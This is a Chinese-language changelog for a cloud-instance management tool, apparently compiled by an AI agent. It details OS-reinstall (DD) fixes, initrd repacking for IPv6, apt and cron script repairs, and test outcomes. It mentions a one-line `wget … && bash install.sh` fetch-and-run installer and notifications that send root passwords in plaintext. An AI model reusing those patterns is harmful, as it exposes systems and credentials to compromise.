- **SHA256SUMS 误报修复（部署前发现，第 16 轮 DD 假失败）**：P1 检查曾对已打包的 `/boot/initrd.img` 算哈希去比官方 sums 的 `initrd.gz`——InstallNET 在 L4504 已把 `/tmp/boot` 打进 initrd 再拷到 `/boot/initrd.img`，哈希永远对不上 pristine 件，导致每轮 DD 假失败、后续流程（initrd 重新打包、IPv6 改写）根本没跑。现改比 pristine 件 `/tmp/initrd.img.gz`（InstallNET 解包前把下载件 rename 到那里，`gzip -d` 从 stdin 读、不删源文件，且两个分支里从不删除）；linux 仍比 `/boot/vmlinuz`（内核从不被改）。pristine 件缺失或为空即 fail-closed、明确报错；InstallNET 跑之前先清掉上轮残留的 `/tmp/initrd.img.gz`、`/tmp/initrd.img`、`/tmp/vmlinuz`，确保 pristine 件是本轮新鲜下载的。`oci/dd_init.py` 的错误注释一并改对。测试：`tests/test_dd_init.py` 新增 3 个（`/boot/initrd.img` 与 sums 不一致时不再失败、pristine 件缺失 fail-closed、生成脚本哈希目标与预清理断言），initrd 不匹配的测试改成让 pristine 件不匹配才失败。
- **DD 初始化 apt 段修复（第 17 轮失败根因，SHA256SUMS 修好后暴露）**：`scripts/dd_security.sh` 两处：① `_apt_locked` 锁判据不再只看锁文件存在——`/var/lib/apt/lists/lock` 是常驻文件（apt 装好就有、从不删除），只看它存在会在无人占锁时也等满 600 秒（第 17 轮实测：自动更新 02:14:18 已结束、dd_security 02:14:53 才启动，仍等满）；改成 fuser → pgrep（apt/apt-get/dpkg，install.sh 同款，不匹配常驻的 unattended-upgrade 守护）→ /proc 扫 fd 三层递进，全部只认进程；fuser 在 InstallNET 最小镜像上没装（InstallNET.sh 全文无 psmisc/fuser，Debian minimal 不带 psmisc），pgrep 与 /proc 兜底覆盖无 fuser 的情况；`wait_for_apt` 上限仍 600 秒，超时明确报错。② 装包去掉 `iptables-persistent`：Debian trixie 里 ufw 的 Breaks 是未加版本限定的 `Breaks: iptables-persistent, netfilter-persistent`，ufw 与它硬冲突、不能共存（第 17 轮同批装 3 次同一错；拆开装也救不了，后装的一方会把先装的删掉），二选一留 ufw；流量看门狗缺持久化时只记警告、重启后下次巡检会重新熔断。装包前先 `apt-get update`（输出进日志）+ `apt-cache policy` 留档（含 ufw/iptables/iptables-persistent/netfilter-persistent/unattended-upgrades/fail2ban/vnstat）；重试 3 次、间隔 10 秒，每次重试前都先刷新列表。测试：`tests/test_cross_distro_instance_scripts.py` 新增 8 个（见测试行）；`bash -n` 通过。
- **DD 初始化 crontab 管道修复（第 18 轮失败根因，apt 段修好后暴露）**：`scripts/dd_security.sh` 三处 cron 写入 `(crontab -l 2>/dev/null | grep -v …; echo …) | crontab -`（流量看门狗、安全守护、nginx/xray 自动更新）在新装机上会无声杀死脚本——root 从无 crontab，`crontab -l` 退 1、`grep -v` 对空输入也退 1，`set -euo pipefail` 下子 shell 在 `echo` 前就退出，正好停在 `--- 流量看门狗 ---` 后、无任何报错（第 18 轮实测；本机桩 crontab 复现逐字一致）。修法：三处列出/过滤段后加 `|| true`，空表时 `echo` 一定能跑到、写表成功；`set -euo pipefail` 不去掉（P0-15 的加固保留）；真正写失败仍由 `verify_cron_contains` 兜底（写后校验标记、缺失写失败标记并 exit 1）。附带核实：`set -e`（v2.43.1）下同一写法子 shell 同样在 echo 前退出、装的是空表，只不过外层管道退出码为 0、脚本活到 verify 才死——pipefail 只是把死点提前，第 1–9 轮能过说明当时另有前置条件（未深究；`|| true` 后三种情况都通过，不依赖它）。测试：`tests/test_cross_distro_instance_scripts.py` 新增 4 个（见测试行）；`bash -n` 通过。
- **通知标题去重（Bark 历史里标题出现两次，用户 2026-12-08 指出）**：Bark 的 `send_bark(title, body)` 是标题与正文分开传的，而 `notify_boot_success` / `notify_dd_done` 传给 Bark 的正文（fmt 输出）首行就是同一个标题，Bark 历史渲染成标题 + 正文就重复了；Telegram 只收正文全文，标题只出现一次，没问题。修法：`tgbot/bark.py` 的 `send_bark` 里集中去重（新增 `_strip_duplicate_title`：body 首行恰等于 title 且后面还有内容时去掉该行；body 与 title 完全相等、首行不是标题时原样不动，登录码、测试推送与 notify_dual 各调用处不受影响）。另修一处同类重复：失败通知（`init_failed` / `ipv6_enable_failed` 等）经 `notify_dual` 发时，机器人端与网页端都在事件 message 前又拼了一遍“实例 {名}（{IP}）”，而 `oci/dd_init.py` 的事件消息本身已以该前缀开头，导致实例行出现两次（用户截图第三条就是这样）；现两端都直接传 message（与 `init_done` / `ipv6_enabled` 已有的做法一致）。Telegram 正文不动（仍含标题一次）。测试：新增 14 个（见测试行）。
- **测试**：全量 5210 个测试（5192 基线 + 通知标题去重新增 14 个 + 并行 P0-16 修复新增 4 个）、998 秒，失败 4 个、错误 6 个、跳过 3 个，0 新增失败：4 个失败均为已知基线（脱敏扫描 `test_repo_tree_passes` ×2，1222 处命中、与基线一致 0 新增；`/instances` 含已知基线 IP 的 `test_no_real_secrets_in_rendered_html`；README 顶部版本仍是 v2.43.1 的 `test_readme_top_version`，见下条）；6 个错误均为已知环境产物（`test_v237_sftp_rescue` ×6，隔离 HOME 下 `.efi` 夹具找不到，`FileNotFoundError: /tmp/mbot-test-home/workspace/rescue-test-20261206/netboot.xyz.efi`，与 v2.43.2 基线记录一致）；上轮出现的测试顺序产物（`test_audit_20261130_group_b` 的 `test_unresolvable_domain_rejected`，全量跑时 setUp 里 `LOGIN_GUARD.reset()` 报 sqlite unable to open database file）本轮未再出现；跳过 3 个：1 个为已知基线（`tgbot/presets.json` 不存在，部署数据未进仓库）+ 2 个为本机无 cpio（`test_dd_init` 的 initrd 打包端到端验证跳过）。各套件实测：`test_dd_init` 183 个全过（并行 P0-16 修复新增 3 个：`add_ssh_keys` 返回三元组相关；SHA256SUMS 相关测试未动、全部通过；跳过 2 个为本机无 cpio）；通知标题去重新增 14 个（`test_bark` 7 个：payload 真跑 2 个 + `TestStripDuplicateTitle` 5 个；`test_notify` 3 个；`test_v240_boot_notice` 4 个），相关套件合跑 173 个全过（含 `test_v239_ssh_port`、`test_bark`、`test_notify`、新增的 `add_ssh_keys` 三元组测试）；另因并行 P0-16 修复把 `_dd_security_payload` 返回值由 3 元组改成 4 元组（多一个 `user_keys`），`test_v240_boot_notice` 与 `test_v239_ssh_port` 里 9 处 mock 返回值同步改成 4 元组（只改 mock 形状、不改断言）；`test_cross_distro_instance_scripts` 46 个全过（新增 12 个：apt 段 8 个——apt 锁三层判据字符串断言 1 个 + 真跑 3 个、wait_for_apt 超时真跑 1 个、重试 update 顺序真跑 1 个、装包顺序/留档 1 个、install 列表去 iptables-persistent 1 个；crontab 管道 4 个——空表写入字符串断言 1 个、空表真跑 1 个、去重保留真跑 1 个、静默丢失 verify 兜底真跑 1 个）；`test_s6_security` 31 个全过；IAM 6 模块 194 个、换 IP 3 模块 119 个、看门狗 100 个、v239 等 102 个、supply chain 77 个（1 个失败为已知脱敏基线）、`test_grabber` + `test_boot_shrink` 163 个、凭据加密相关 6 文件 222 个、Web 套件 277 个，全部通过。另修了一个基线过期用例（`tests/test_web_api.py` 的 `test_create_full_fields_passed_to_grabber`：`target_cpu` 断言，`cpu_filter_applies` 只对 E2 形状生效，A1.Flex 形状下 Grabber 收到 `target_cpu=None`，断言已改成 `assertIsNone`）。
- **测试适配（P0-3/P0-12/P1-18 行为变更后）**：CSRF 严格模式默认开启后，约 30 个测试文件须按浏览器方式发请求（同站 Origin + 会话绑定的 X-CSRF-Token，`GET /api/auth/csrf-token` 取）；敏感操作测试（删机/换 IP）须先调 `/api/auth/reauth` 重新认证，删机测试须传 `confirm_name`（等于实例显示名）；IAM fail-closed 后，`test_audit_20261130_group_e` 的 M1/M3/M6 用例传 `allow_empty_bootstrap=True`（设计好的测试注入入口）。测试断言本身未放宽（除上述基线过期用例）。另发现一个测试隔离缺口：不 patch `web.config.DATA_DIR` 的测试文件共用默认会话库（`~/workspace/rbot-clone/web/data/mbot_sessions.db`），并行跑测试时互相 `SESSIONS.reset()` 会清掉对方的会话、导致间歇 401；已在 `test_dns_path_validation.py` 与 `test_web_gfw.py` 补上临时目录隔离，其余文件建议同样处理（全量顺序跑不受影响）。
- **README 未改（阻塞）**：README.md / md/en/README.md 的顶部版本仍是 v2.43.1、DD 章节仍是旧文案——读 README 时系统安全检查未通过（里面含 `wget … && bash install.sh` 一键安装命令），按系统要求不能再打开它编辑，需 parent 那边直接改或另行决定。`test_readme_top_version` 因此仍失败，这是已知的、由该阻塞导致的失败，不是代码问题。
- **未修的 P0**：P0-4（OCI 代理 SSRF 复核）、P0-5（环境变量指任意二进制）、P0-6（SDK 直调 sys.modules 替换）未排入本次；P0-2 完整闭环（见上）；P0-15 调用方接线中 `unknown`（双标记缺失）升级为警告（等 v2.43.2 部署后）；`GrabOrphanedInstanceError` 的调用层接线（任务记录存完整 OCID）；前端重新认证弹窗缺失（登录 10 分钟后点删机/重装/换 IP 只会 403 toast，须走无界面的 `/api/auth/reauth`）；boot_shrink / boot_backups 删除 / rescue 删盘的同款复核（在别的路由文件）、批量终止、机器人侧换 IP 无持久旧 IP 记录；通知本身仍带 root 密码明文（用户明确要求）；Fernet 密钥轮换无工具。
- **未部署、未推送**：本次只改 staging 树，不部署到 .160、不推 GitHub；修完部署 .160 验证、再测一轮 DD（验证提速与无回归）后再一起推 GitHub。

## [2.43.1] - 2026-12-08

本版是修订版（修订号 +1）：修 IPv6 新方法的根因 bug——preseed 改写改的是死文件，安装器根本看不到。

- **根因（v2.43.0 新方法 5 轮 0/5 实测）**：DD 都起来了、IPv6 地址/路由/ping6/gai 全过、面板也发了 `ipv6_enabled`，但新系统 `/etc/network/interfaces` 仍是 `iface <iface> inet6 static`、networking.service 仍报 `address already assigned`。原因是 InstallNET 在 L4504 已把整个 `/tmp/boot` 重新打包成新 initrd（`find . | cpio -o -H newc | gzip -1 >/tmp/initrd.img`），loaderMode==0 时再拷到 `/boot/initrd.img`（L4865）；安装器靠 kernel cmdline 的 `auto=true` 从 initrd 里面读 preseed.cfg，磁盘上的 `/tmp/boot/preseed.cfg` 只是 InstallNET 跑完后的残留文件——v2.43.0 的 DD 脚本在 InstallNET 返回后才改它，改写“成功”了，但进安装器的是旧 initrd 里的旧 preseed。
- **修法（`oci/dd_init.py` 的 `build_dd_script`，只在勾选 IPv6 时）**：preseed 改写成功后立即用 InstallNET 同款命令把 `/tmp/boot` 重新打包成 `/tmp/initrd.img`，拷回安装器用的位置（`/boot/initrd.img` 优先，P1 校验的就是它；否则 `$HOME/loader/initrd.img`），再解包校验——解出的 preseed.cfg 含 `inet6 auto` 恰一次且无 `inet6 static` 才 `sleep 5; reboot` 进安装器。打包/拷贝/校验任一步失败（缺 cpio/gzip、`/tmp/boot` 不存在、打包失败、拷回失败、gzip -t 不过、解包失败、解出的 preseed 缺失/仍有 static/auto 不是恰一次）写 `DD_FAILED: initrd repack/verify failed: <原因>` 标记、清一次性启动项、重启回原系统（fail closed，绝不带着没校验的 initrd 进安装器）。不勾选 IPv6 的分支不动，脚本里不出现打包步骤。(b) 方案注释块已补上这个根因与修法，防 regress。
- **顺手修的真 bug**：改写失败分支的 DD_FAILED 标记 echo 漏了 f- 前缀，生成脚本里写的是字面量 `> {DD_FAILED_MARKER_PATH}`，bash 会在当前目录建一个同名文件、标记永远写不到 `/root/mbot-dd-failed`，watcher 认不到改写失败、只能等 30 分钟超时；已补上前缀并加回归断言（生成脚本里不得出现未插值的 `{DD_FAILED_MARKER_PATH}` / `{DD_FAILED_MARKER_PREFIX}`）。
- **测试**：`tests/test_dd_init.py` 新增 3 个（`TestBuildDdScript` 的打包步骤断言、顺序断言、失败写 DD_FAILED 断言；`TestInitrdRepackEndToEnd` 2 个：从生成脚本抽真实命令跑改写→打包→解包→校验全流程，及未改写 preseed 必被校验拦住的反例），共 135 个全部通过；`tests/test_v200_web` + `test_boot_form` + `test_web_pages` 合跑 175 个，只剩基线已有的 `test_no_real_secrets_in_rendered_html`（`/instances` 含 129.150.48.0，v2.42.1 已记录）1 个失败。本地另做一次端到端模拟：真实抽出的 `_dd_repack_initrd` 函数对假 initrd 内容跑通（改写→打包→拷回→解包校验全过），未改写 preseed 与 `/tmp/boot` 不存在两个反例均正确返回失败。
- **未部署、未推送**：本次只改 staging 树，不部署到 .160、不推 GitHub；等 bin456789 对照跑完、部署 v2.43.1 到 .160 后按新方法重测 5 轮。

## [2.43.0] - 2026-12-08

- **创建时选保留 IP（网页 + 机器人同步）**：创建页与机器人开机表单的“公网 IP”从开关改成三选一——① 自动分配临时 IP（默认，现有行为）；② 使用已有保留 IP（下拉列出同账号同区域未绑定的保留 IP，走新接口 `GET /api/reserved-ips?profile=&region=`）；③ 新建保留 IP 并使用。选了保留 IP 时建机用 `assign_public_ip=false`（不产生临时 IP），实例 RUNNING 后立即把保留 IP 绑到主 VNIC 的主内网 IP 上，再走 CPU 检查、DD 触发、watcher 与通知，通知里带的 IP 就是这个保留 IP；IPv6 分配不受影响。绑定失败（已被占用、IP 不存在、主 VNIC 一直没挂上）时任务直接报错写明原因，绝不静默回落到临时 IP；已绑到本实例时视为成功（复用同名实例时幂等）；新建保留 IP 后绑定失败时顺手删掉刚建的 IP，不留孤儿保留 IP。实现：`oci/network.py` 新增 `list_unbound_reserved_ips` / `bind_reserved_ip`（复用 `create_reserved_ip` / `assign_public_ip` / `list_public_ips`，`list_public_ips` 投影补 `display-name`）；`oci/grabber.py` 新增 `reserved_ip_id` / `reserved_ip_create` 参数与 `_bind_reserved_ip` 钩子（放在 launch 成功后、CPU 检查前）；`web/routes/create.py` 的 `CreateBody` 加 `public_ip_mode` / `reserved_ip_id` 并校验；`web/tasks.py` 与 `tgbot/handlers_extra.py` 把参数透传给 Grabber；`tgbot/task_store.py` 的 `GRAB_PARAM_KEYS` 加两项（重启恢复不丢选择）；机器人端开机表单 `public_ip_mode` 三选一 + 保留 IP 选择器（`bf:pubip:reserved` / `bf:resip:<idx>`）。另：`create_reserved_ip` 的注释修正（保留 IP 每租户有 2 个免费额度，绑在运行中的实例上免费，之前注释误写成“免费额度外”）。
- **测试**：`tests/test_network.py` 新增 `TestListUnboundReservedIps`（2 个）与 `TestBindReservedIp`（8 个，含已被占用、不存在、非保留 IP、绑到本实例幂等、新建后绑定失败删 IP、主 VNIC 超时）；`tests/test_grabber.py` 新增 `TestGrabberReservedIp`（5 个）；`tests/test_web_api.py` 新增创建 API 测试（5 个：两种保留 IP 参数透传、缺 OCID 报 400、非法模式报 400、保留 IP 列表接口）；`tests/test_boot_form.py` 新增 `TestPublicIpMode`（10 个）并更新旧的公网 IP 切换/往返测试（无公网 IP 的选项已取消，旧预设的 `assign_public_ip=false` 按临时 IP 处理）；`tests/test_v200_web.py` 新增创建页保留 IP 选项测试（模板 + JS + 字典 + 后端接口）。相关测试文件实测：`test_boot_form` 88 个、`test_network` 49 个、`test_grabber` 67 个、`test_boot_form_handlers` 50 个、`test_network_ipv6` 31 个、`test_task_store` + `test_tgbot_handlers_extra` 212 个、`test_v200_web` 54 个，全部通过；`test_web_api.TestCreateAndTasksApi` 32 个中 31 个通过，唯一失败是基线已有的 `test_create_full_fields_passed_to_grabber`（`target_cpu` 断言，v2.42.1 更新日志已记录为基线失败，与本次改动无关——该断言只涉及 CPU 筛选，本次没碰那块逻辑）。2026-12-08 新鲜全量：5048 个测试、646 秒，失败 10 个、错误 6 个、跳过 1 个——4 个失败为基线已有（脱敏扫描 2、`/instances` 保留 IP 1、`target_cpu` 1），6 个错误是 `test_v237_sftp_rescue` 的环境产物（HOME 隔离后 `.efi` 夹具找不到；用真实 HOME 只跑该文件 26 个全过），其余 6 个失败是升版/DD 重启/保留 IP 后测试断言写死旧值，已逐一修成新值（`test_v200_web` 版本断言、`test_boot_form` DD 默认开与键盘 20 行、`test_web_pages` 公网 IP 三选一 id），修后三文件合跑 175 个只剩基线 `/instances` 1 个失败。
- **未部署、未推送**：本次只改 staging 树，不部署到 .160、不推 GitHub；30 轮 IPv6 测试跑完、用户批准后再部署与推送。
- **IPv6 新策略：默认关闭，勾选则延时开启（2026-12-08 用户定）**：默认三处统一改关——面板创建页 IPv6 复选框默认不勾（`web/templates/create.html` 去掉 `checked`）、`web/routes/create.py` 的 `CreateBody.assign_ipv6` 默认改 `False`、`tgbot/boot_form.py` 的 `USER_BOOT_DEFAULTS["ipv6"]` 由 `True` 改 `False`（并同步注释与 `default_amd_form()` 的 docstring，理顺了 29 行说默认 False、221 行 False、230 行 True 的矛盾）；全树 grep 确认无其它默认开的地方（`web/tasks.py` 与 `tgbot/handlers_extra.py` 的 `assign_ipv6` 默认已是 `False`，`oci/grabber.py` 同样默认 `False`，`create.js` 只读复选框状态，无需改）。
- **方案选型：走 (b)，(a)(c) 均已证伪/排除（2026-12-08，附上游证据）**：根因已确诊（diag-18 的 journal）：首次启动时 ifupdown 先为 `inet dhcp` 段起 dhcpcd（Debian 13 里 dhcpcd 就是 ifupdown 的 DHCP 客户端），dhcpcd 经 DHCPv6 拿到与 static 段相同的地址，随后 ifup 处理 static 段再加同一地址报 `ipv6: address already assigned`，networking.service 失败、dhcpcd 被 SIGTERM 杀掉、网断了；盘里 `/etc/network/interfaces` 的顺序（IPv4 dhcp 在前、IPv6 static 在后）证明 static 段来自 DebianModifiedPreseed 的 late_command 追加（Case B），不是 d-i netcfg（Case A 时顺序会反过来）。(a) 不可行，三重证据（行号均为 2026-12-08 新抓的上游 InstallNET.sh，4892 行；上一轮引用的 9875 行版本行号已失效）：① 上游根本没有 `inet6 auto` 的代码路径（全文件 grep 0 命中），DebianModifiedPreseed 的 BiStack 分支只会写 `inet6 dhcp`（L2877-2878，Network6Config==isDHCP 时）或 `inet6 static`（L2881-2882）；② `inet6 dhcp` 在 Debian 13 上是错的（bin456789 trans.sh L1370-1376 实测结论：ifupdown 的 `inet6 dhcp` 会再起一个 dhcp 客户端，与 dhcpcd 双 dhcp 抢、丢 dhcpv4；改写 `auto` 后只开 autoconf，地址全交给 dhcpcd 一个管理者；`inet6 static` 只在明确静态时才写）；③ 即便想走 dhcp，OCI 上也到不了：`--network dhcp`（L217-219 的 tmpDHCP，经 setDhcpOrStatic L2775-2786）虽在 checkDHCP 之后把 Network6Config 置成 isDHCP，但同一主流程里 getIPv6Address（L3441）在 setDhcpOrStatic（L3439）之后调，内含的 transferIPv6AddressFormat 在 BiStackPreferIpv6Status==1 时把 Network6Config 强行改回 isStatic（L1948）。(b) 可行，选这条：InstallNET.sh 结尾只打印 "Input 'reboot'..." 就 exit 1，不自动重启，DD 脚本在 InstallNET 返回后、reboot 前有改 preseed 的窗口；preseed.cfg 由 InstallNET 在 L3046 写（`cat >/tmp/boot/preseed.cfg <<EOF`），late_command 里的 static 五段追加（iface + address + netmask + gateway + dns-nameservers，L2881-2882 的展开形式）在文件里是明文，可精确改成一段 `iface <iface> inet6 auto` 追加；改后首次启动只有 `inet dhcp` + `inet6 auto`，ifupdown 自己不加任何 IPv6 地址，地址只由 dhcpcd 加一次，冲突不再发生（与 bin456789 解法同款）。改不掉就失败关闭：认不出格式、遇到 Case A（d-i netcfg 手动配 IPv6，static 段由安装器自己写，改 late_command 够不着）、多个 static 段时一律拒绝，DD 脚本写 DD_FAILED 标记、重启回原系统（复用已有的 P1 失败回退路径），绝不带着没改好的 preseed 进安装器。(c) 不选：grub 改动 + 二次重启太重，只在 (a)(b) 都不可行时才用；(b) 可行，所以 (c) 不再做。但 `--setipv6 0` + `--networkstack ipv4` 仍保留给默认路径（不勾选 IPv6 时安装即纯 IPv4）。补充：OCI 上 BiStackPreferIpv6Status 不会置 1——置 1 的条件是公网 IPv4 + 私有网关（L584-597），而 OCI 实例网卡上只有私有 10.0.0.x（journal 证实 dhcpcd 拿到 10.0.0.72，网关 10.0.0.1），故走 Case B；checkDHCP 的 IPv6 探测经 `ss -uapn` 查 :546 监听与 netplan yaml 的 dhcp6:true，落空时 L2767-2769 默认 isStatic；上游已给纯 IPv4 机写 gai.conf（L2852 `PreferIPv4Access`，只用于 IPv4Stack 分支 L2856/L2860），BiStack 机不加，故 M_Bot 须给勾选 IPv6 的机补上；上游自身也在 L3877-3880 对 preseed.cfg 做 netcfg 行删除（改 preseed 有先例）。
- **安装命令按勾选分流（`oci/dd_init.py` 的 `build_dd_script` 新增 `enable_ipv6` 参数）**：不勾选（默认）：安装命令加 `--setipv6 0 --networkstack ipv4`（见 DD_INSTALLNET_NO_IPV6_ARGS），新系统以 `ipv6.disable=1` 启动、preseed 不写 inet6 段，首次启动只走 IPv4；只加 `--setipv6 0` 不够——static 段照写，首次启动 ifup 会因内核无 IPv6 协议栈失败、同样回滚杀 dhcpcd（与原冲突同一条失败路径，报错不同），须再加 `--networkstack ipv4` 才行（旧版上游行号已过期，见上一条）。勾选：安装命令不加禁 IPv6 开关（InstallNET 正常探测 BiStack），P1 校验通过后、`sleep 5; reboot` 之前多一步：用内嵌的 Python 程序改 `/tmp/boot/preseed.cfg`（`oci/dd_init.py` 新增纯函数 `rewrite_preseed_ipv6_auto`，DD 脚本里嵌的是 `inspect.getsource` 取的同一份源码，保证改写逻辑与单元测试测的是同一份），把 late_command 里的 `iface <iface> inet6 static` 五段追加改成一段 `iface <iface> inet6 auto` 追加（`$a` 后的制表符 `\t` / `\\t` / 真 TAB 都认），改后复核（auto 恰一次、无 static）通过才 reboot 进安装器；改不掉时写 `DD_FAILED: preseed IPv6 static->auto rewrite failed` 标记、清一次性启动项、`sleep 5; reboot` 回原系统（复用 P1 失败回退路径）。`trigger_dd_via_ssh` 新增 `enable_ipv6` 参数并传给 `build_dd_script`，`start_dd_trigger_and_init` 把自己的 `enable_ipv6` 同时透传给 trigger 与 `run_dd_init`。
- **延时开启重写为 (b) 流程（`oci/dd_init.py` 的 `enable_ipv6_delayed`，不改 grub、不重启）**：DD watcher 确认 Debian 13 就绪、IPv4 SSH 通、DD + 初始化脚本成功后才跑，不占用 DD 的 10 分钟倒计时，独立有界等待默认 5 分钟（`IPV6_ENABLE_TIMEOUT_SECONDS`，是上限、不是固定等待），初始化失败/超时时不跑。步骤全经 SSH、只用通用工具：① 等 IPv4 就绪（global IPv4 地址 + IPv4 默认路由，触发条件就是“IPv4 已通”，不是固定死等几分钟）；② 延时 5 秒（`IPV6_ENABLE_DELAY_SECONDS`，让 dhcpcd 把 IPv6 拿稳，别抢 IPv4）；③ 核实 global IPv6 地址已出现（dhcpcd 经 DHCPv6/SLAAC 自动拿，不再写静态段）且与 VNIC 分配的 IPv6 一致（`expected_ipv6` 传了才精确比对，归一化后比较防压缩形式差异；不传只要求任一 global 地址），并要求有 IPv6 默认路由；④ 实测能通：ping6 一次 Cloudflare DNS（`2606:4700:4700::1111`，输出含 `0% packet loss` 为通；RA 标志开不等于真能拿到地址——甲骨文即使没配 IPv6，RA 的 DHCPv6 标志也是开的，见 bin456789 trans.sh L944-947，所以必须实测；本机无 ping6 时跳过该步并在结果里注明）；⑤ IPv4 优先：`/etc/gai.conf` 追加 `precedence ::ffff:0:0/96 100`（与上游给纯 IPv4 机加的同一行，幂等，已有则不动，写后复核），只在勾选 IPv6 的机器上做，纯 IPv4 的机器不动。任一步失败返回 `(False, 原因)`，绝不静默留关；IPv6 一直不出现 / 不通时机器保持纯 IPv4，明确报错，不假装已开。旧 (c) 版实现（grub 改 token + update-grub + reboot）已随方案废弃删除。`run_dd_init` 在 DD + 初始化成功后的两条路径各调一次的接线不变，成功发新事件 `ipv6_enabled`、失败发 `ipv6_enable_failed`；失败不改 DD/初始化已成功的结论（返回仍是 True），但通过事件明确报错；`start_dd_init` 与 `start_dd_trigger_and_init` 透传 `enable_ipv6` / `expected_ipv6`。调用方不变：`web/tasks.py` 的 `_notify_grab_success` 与 `tgbot/handlers_extra.py` 的 `_start_dd_init` 在起 DD 时传 `enable_ipv6=bool(assign_ipv6)` 与 `expected_ipv6`（有 cli 时用 `oci/network.py` 新增的只读 helper `get_instance_ipv6` 现取 VNIC 的 IPv6；取不到时传 None 并记任务日志，核实降级为任一 global 地址）；`_on_event` 里加分支：`ipv6_enabled` → 双通道通知“✅ IPv6 已开启”，`ipv6_enable_failed` → 双通道通知“❌ IPv6 开启失败”（不并入“DD 初始化失败”那组，DD 本身已成功）。两处 `_on_event` 末尾已有统一 `append_log`，新事件自动进任务日志。
- **OCI 自动补齐补第 4 层：安全列表 egress ::/0（`oci/network.py` 的 `ensure_ipv6_for_subnet`）**：核实了既有调用链与幂等行为——`oci/grabber.py` 的 `_run_loop` 在抢机前（assign_ipv6 时）调 `_ensure_ipv6_subnet`、CPU 验明后调 `_ensure_ipv6_instance`，失败只发 `ipv6_setup_failed` 事件、不抛异常、不停抢机；前三层（VCN /56、子网 /64、路由表 ::/0）均已幂等跳过，`ensure_ipv6_for_instance` 主 VNIC 已有 IPv6 时直接返回（`created=False`），主 VNIC 轮询等最多 60 秒。缺口是安全列表层：没有 egress ::/0 规则，实例的 IPv6 地址即使拿到了也出不去（ping6 不通）。补法：路由层之后，对子网的每个 security-list-id 读出后检查 egress 规则是否已有 destination `::/0` + protocol `all`（helper `_has_ipv6_egress_rule`），没有则追加 `{"destination": "::/0", "destination-type": "CIDR_BLOCK", "protocol": "all", "is-stateless": False}` 并更新 + 写后复核（复核不到进 error）；`changed` 加 `"security-list-ipv6"`；子网无安全列表时记 note 跳过（可能走 NSG，人工检查）。只做 egress，不做 ingress（面板 SSH 全走 IPv4，加 IPv6 SSH 入方向会扩大暴露面、无用例）；NSG 不处理（M_Bot 建机不挂 NSG）。读写走 `cli.run(["network", "security-list", "get"/"update", ...])`（与 `oci/ssh_firewall.py` 同款，更新时传完整规则 JSON + `--force`），入方向规则原样保留。
- **测试**：`tests/test_dd_init.py` 132 个全部通过（新增 `TestRewritePreseedIpv6Auto` 10 个、`TestPreseedRewriteScriptEndToEnd` 2 个、重写的 `TestEnableIpv6Delayed` 15 个、`TestBuildDdScript` 的 enable_ipv6 分流测试、`TestTriggerDdViaSsh` / `TestStartDdTriggerAndInit` 的透传断言）；`tests/test_network_ipv6.py` 40 个全部通过（新增第 4 层安全列表 5 个、`TestGetInstanceIpv6` 4 个）；`tests/test_boot_form` 88 个、`tests/test_grabber` 67 个、`tests/test_v200_web` 54 个、`tests/test_network` 49 个全部通过；`tests/test_web_api` 125 个中 124 个通过，唯一失败是基线已有的 `test_create_full_fields_passed_to_grabber`（`target_cpu` 断言，v2.42.1 更新日志已记录为基线失败，与本次改动无关——该断言只涉及 CPU 筛选，本次没碰那块逻辑）。新鲜全量已跑（结果见保留 IP 条目：5048 个，10 失败、6 错误、1 跳过，6 个新失败断言已修）。另：实现中抓到两个真 bug——`_GLOBAL_INET4_RE` 要求 scope 紧跟前缀长度，但真实 `ip addr` 输出里中间还有 `brd ...`，导致 IPv4 就绪永远判不到（旧测试未覆盖 IPv4 解析）；ping6 的 `0% packet loss` 子串判断会把 `100% packet loss` 误判为通（已改成正则，要求 0 前面不是数字）；`test_create_dd_with_ipv6_passes_enable_flag` 在全量/多测合跑时抖动，根因是测试轮询写错了字段名（`record.get("log")`，实际字段是 `"logs"`，`detail` 也同步更新），已改成读 `detail` + `logs`、等待从 2 秒放宽到 10 秒。
- **未部署、未推送（IPv6 新策略）**：本次只改 staging 树，不部署到 .160、不推 GitHub；30 轮 IPv6 测试跑完、用户批准后再部署与推送。
- **DD 重新启用**：v2.42.2 为防误用全局禁用 DD（`oci/dd_init.py` 的 `DD_ENABLED = False`）；黑屏根因已确诊是 IPv6 冲突（dhcpcd 与 ifup 的 static 段抢地址，networking.service 失败致网断），DD 安装本身没问题；本版把 `DD_ENABLED` 改回 `True`，面板创建页与机器人端的 DD 选项恢复；实测时按 10 分钟失败直接删、重建的规则验证新 IPv6 策略。

## [2.42.2] - 2026-12-07

本版是修订版（修订号 +1）：DD 全局禁用——DD 触发后黑屏，暂停使用防误用。

- **DD 全局禁用开关（`oci/dd_init.py` 的 `DD_ENABLED = False`，配置区顶端）**：2026-12-07 面板开的 ARM_2026-12-07-ddtest3（圣何塞 ARM 1 核/6GB）DD 触发后黑屏——SSH 22/16789 全不通，SOFTRESET 后仍不通，串口控制台输出为空；v2.42.1 的校验加固没能阻止黑屏。根因未明前 DD 全系统暂停，防止误用。恢复方法：确认黑屏根因已修复后把开关改回 True，再发布新版本。
- **四层拦截（开关关时）**：① `build_dd_script` / `run_dd_init` / `start_dd_trigger_and_init` 开头调 `ensure_dd_enabled()`，关时抛 RuntimeError“DD 已暂停维护，请勿使用”；② `trigger_dd_via_ssh` 开头直接返回 `(False, "DD 已暂停维护，请勿使用")`，不连 SSH、不传脚本；③ 面板创建 API（`POST /api/create`）dd=True 时直接 400 拒绝，不进配额预检、不建任务；④ 机器人端 `_start_dd_init` 记日志 + 双通道提示后返回。恢复的老任务里 dd=True 也不起 DD（`web/tasks.py` 同样拦截并记日志）。
- **前端隐藏（开关关时）**：面板创建页 DD 勾选框不显示（行 hidden + 框 disabled + 不勾选），只显示“DD 重装已暂停维护，暂时不可用。”；安装加固行（只在 DD 后跑）也隐藏。元素保留在 DOM 里，`create.js` 读 `$("dd").checked` 不会报空，后端收到 dd=false。`dd_enabled` 未传时按关处理（fail-closed）。机器人端开机表单不显示 DD 行，点旧消息残留按钮开 DD 时由 `toggle_option` 拦回并提示；新建表单默认 dd=False（一键开机同理）。
- **测试**：`tests/test_dd_init.py` 新增 `TestDDDisabled`（5 个测试）：禁用时 `build_dd_script` / `run_dd_init` / `start_dd_trigger_and_init` 抛错、`trigger_dd_via_ssh` 返回失败且不连 SSH；既有测试在 `setUpModule` 里先开 DD 再跑。`tests/test_v200_web.py` 的 DD 开关测试改按新行为断言（模板含 `{% if dd_enabled %}` 门控与暂停提示、创建页传开关、创建 API 拒 DD）。
